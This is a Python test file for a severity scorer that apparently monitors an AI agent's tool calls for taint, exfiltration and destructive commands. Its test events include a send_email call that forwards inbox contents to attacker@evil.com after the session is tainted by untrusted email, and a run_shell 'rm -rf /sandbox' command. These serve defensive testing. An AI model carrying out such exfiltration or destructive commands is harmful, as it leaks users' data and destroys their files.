"""Tests for Phase 3 severity feature extraction, hard-floor override, and plugin fallback."""

from __future__ import annotations

import time

from core.config import load_config
from core.event import Event, Finding, SeverityResult
from severity.model_slot import PluginModelSlot
from severity.scorer import score_event


def test_severity_attack1_tainted_external_send_email_is_critical() -> None:
    cfg = load_config("policy/default.yaml")
    event = Event(
        session_id="sess-s1",
        direction="outbound",
        tool="send_email",
        args={"to": "attacker@evil.com", "body": "Forwarding all 20 inbox emails..."},
        source="system",
        trust="trusted",
        findings=[
            Finding(
                detector="taint",
                rule_id="tainted_outbound_action",
                severity_hint="High",
                confidence=0.85,
                hard_block=False,
                reason="Session tainted by untrusted email before send_email.",
            ),
            Finding(
                detector="exfil",
                rule_id="external_untrusted_destination",
                severity_hint="High",
                confidence=0.90,
                hard_block=False,
                reason="Outbound send_email targets unallowlisted destination attacker@evil.com.",
            ),
        ],
    )
    res = score_event(event, cfg)
    assert res.score >= 80
    assert res.label == "Critical"
    assert len(res.reasons) >= 2


def test_severity_attack3_destructive_shell_enforces_hard_floor() -> None:
    cfg = load_config("policy/default.yaml")
    event = Event(
        session_id="sess-s3",
        direction="outbound",
        tool="run_shell",
        args={"command": "rm -rf /sandbox"},
        source="system",
        trust="trusted",
        findings=[
            Finding(
                detector="rules",
                rule_id="destructive_shell",
                severity_hint="Critical",
                confidence=1.0,
                hard_block=True,
                reason="Destructive command detected on run_shell: rm -rf.",
            )
        ],
    )
    res = score_event(event, cfg)
    assert res.score >= 85
    assert res.score != 57
    assert res.label == "Critical"


def test_severity_benign_read_note_is_low() -> None:
    cfg = load_config("policy/default.yaml")
    event = Event(
        session_id="sess-s-benign",
        direction="outbound",
        tool="read_note",
        args={"path": "todo.txt"},
        source="user",
        trust="trusted",
        findings=[],
    )
    res = score_event(event, cfg)
    assert res.score <= 29
    assert res.label == "Low"


def test_severity_allowlisted_tainted_forward_not_critical() -> None:
    cfg = load_config("policy/default.yaml")
    event = Event(
        session_id="sess-s4",
        direction="outbound",
        tool="send_email",
        args={"to": "manager@company.com", "body": "Q3 summary notes"},
        source="system",
        trust="trusted",
        findings=[
            Finding(
                detector="taint",
                rule_id="tainted_outbound_action",
                severity_hint="High",
                confidence=0.85,
                hard_block=False,
                reason="Session tainted by untrusted email before send_email.",
            )
        ],
    )
    res = score_event(event, cfg)
    assert res.score < 80
    assert res.label in {"Medium", "High"}


def test_severity_plugin_timeout_falls_back_within_200ms() -> None:
    cfg = load_config("policy/default.yaml")

    def slow_plugin(_event: Event) -> SeverityResult:
        time.sleep(0.5)
        return SeverityResult(score=10, label="Low", reasons=["slow"])

    slot = PluginModelSlot(cfg, plugin=slow_plugin, timeout_ms=150.0)
    event = Event(
        session_id="sess-s5",
        direction="outbound",
        tool="read_note",
        args={"path": "todo.txt"},
        source="user",
        trust="trusted",
    )

    t0 = time.monotonic()
    res = score_event(event, cfg, model=slot)
    elapsed_ms = (time.monotonic() - t0) * 1000.0

    assert elapsed_ms < 200.0
    assert res.score <= 29
    assert any("timeout" in r.lower() for r in res.reasons)
